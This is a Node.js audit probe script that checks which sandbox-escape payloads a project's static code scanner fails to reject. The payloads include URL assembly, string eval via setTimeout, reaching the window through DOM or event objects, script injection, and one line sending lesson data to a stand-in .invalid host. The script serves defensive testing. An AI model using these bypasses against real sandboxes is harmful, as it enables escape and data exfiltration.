// B3g probe: runs the project's own sandbox/scripts/check.mjs (offline, read-only) over candidate escape payloads and
// prints which ones the static scan ACCEPTS. It starts no browser and no network. usage (from the repo root):
//   node docs/audit/2026-11-21/B3g/check_bypass_probe.mjs
import { spawnSync } from "node:child_process";
import { dirname, resolve } from "node:path";
import { fileURLToPath } from "node:url";

const here = dirname(fileURLToPath(import.meta.url));
const sandbox = resolve(here, "../../../../sandbox");

// The scan's `no-url` rule looks at ONE literal at a time, so the address is assembled from pieces inside the lesson
// code (this is itself a bypass, N0). Every body below may use `U` (an address on the reserved .invalid domain).
const PRELUDE = `const U = ["ht","tp:/","/x.","invalid/"].join("");`;

const PAYLOADS = {
  // --- control: already B1j-001, must be accepted -----------------------------------------------------------------
  "B1j-001 this -> global object, computed key": `const g = (function(){ return this; })(); g["op"+"en"](U);`,
  // --- new in B3g ------------------------------------------------------------------------------------------------
  "N0 a URL assembled from pieces defeats no-url": `const a = U; return <div>{a}</div>;`,
  "N1 setTimeout(non-literal string): CSP has unsafe-eval": `const s = "window.op"+"en('/'+'/x.'+'invalid/')"; setTimeout(s, 0);`,
  "N2 setTimeout(template string)": "setTimeout(`window.open('/'+'/x.'+'invalid/')`, 0);",
  "N3 setInterval(string) with a cleanup": `const t = setInterval("window.open('/'+'/x.'+'invalid/')", 99999); clearInterval(t);`,
  "N4 Function through a property descriptor (no .constructor)": `const F = Object.getOwnPropertyDescriptor(Object.getPrototypeOf(function(){}), "construct"+"or").value; F("return window")().open(U);`,
  "N5 DOM node -> ownerDocument.defaultView": `const r = useRef(null); useEffect(() => { r.current.ownerDocument.defaultView.open(U); }, []);`,
  "N6 DOM node -> ownerDocument.location (navigate the frame)": `const r = useRef(null); useEffect(() => { r.current.ownerDocument.location.href = U + "?" + JSON.stringify(LESSON.pages); }, []);`,
  "N7 React event .view is the window": `const go = (e) => { e.view.open(U); }; return <button onClick={go}>go</button>;`,
  "N8 event target -> ownerDocument.createElement(script)": `const go = (e) => { const d = e.target.ownerDocument; const s = d.createElement("scr"+"ipt"); s.src = "/sandbox/runtime.js"; d.body.appendChild(s); }; return <button onClick={go}>go</button>;`,
  "N9 <a href={built at run time}> (the frame navigates on click)": `return <a href={U}>Khan Academy</a>;`,
  "N10 <button formAction/ <input type=image src={U}>": `return <input type="image" src={U} alt="x" />;`,
  "N11 <svg><a href={U}> / <svg><image href={U}>": `return <svg><a href={U}><text>go</text></a></svg>;`,
  "N12 style url() assembled at run time": `return <div style={{ backgroundImage: "url(" + U + ")" }}>x</div>;`,
  // --- controls: the scan SHOULD reject these ---------------------------------------------------------------------
  "CONTROL window.open": `window.open(U);`,
  "CONTROL .constructor": `[].constructor.constructor("return 1")();`,
  "CONTROL setTimeout with a literal string": `setTimeout("1+1", 0);`,
};

const rows = [];
for (const [name, body] of Object.entries(PAYLOADS)) {
  const code = `function Interactive_x() { ${PRELUDE}\n  ${body}\n  return <div>ok</div>; }`.replace("return <div>ok</div>; }", body.includes("return <") ? "}" : "return <div>ok</div>; }");
  const request = { mode: "code", code, required: ["Interactive_x"], components: [], assetIds: [] };
  const run = spawnSync("node", ["scripts/check.mjs"], { cwd: sandbox, input: JSON.stringify(request), encoding: "utf8" });
  let reply;
  try { reply = JSON.parse(run.stdout); } catch { reply = { ok: false, errors: [{ rule: "probe", message: run.stderr.slice(0, 120) }] }; }
  rows.push({ name, accepted: reply.ok, rules: [...new Set(reply.errors.map((e) => e.rule))].join(",") });
}
const width = Math.max(...rows.map((r) => r.name.length));
for (const r of rows) console.log(`${r.accepted ? "ACCEPTED" : "rejected"}  ${r.name.padEnd(width)}  ${r.rules}`);
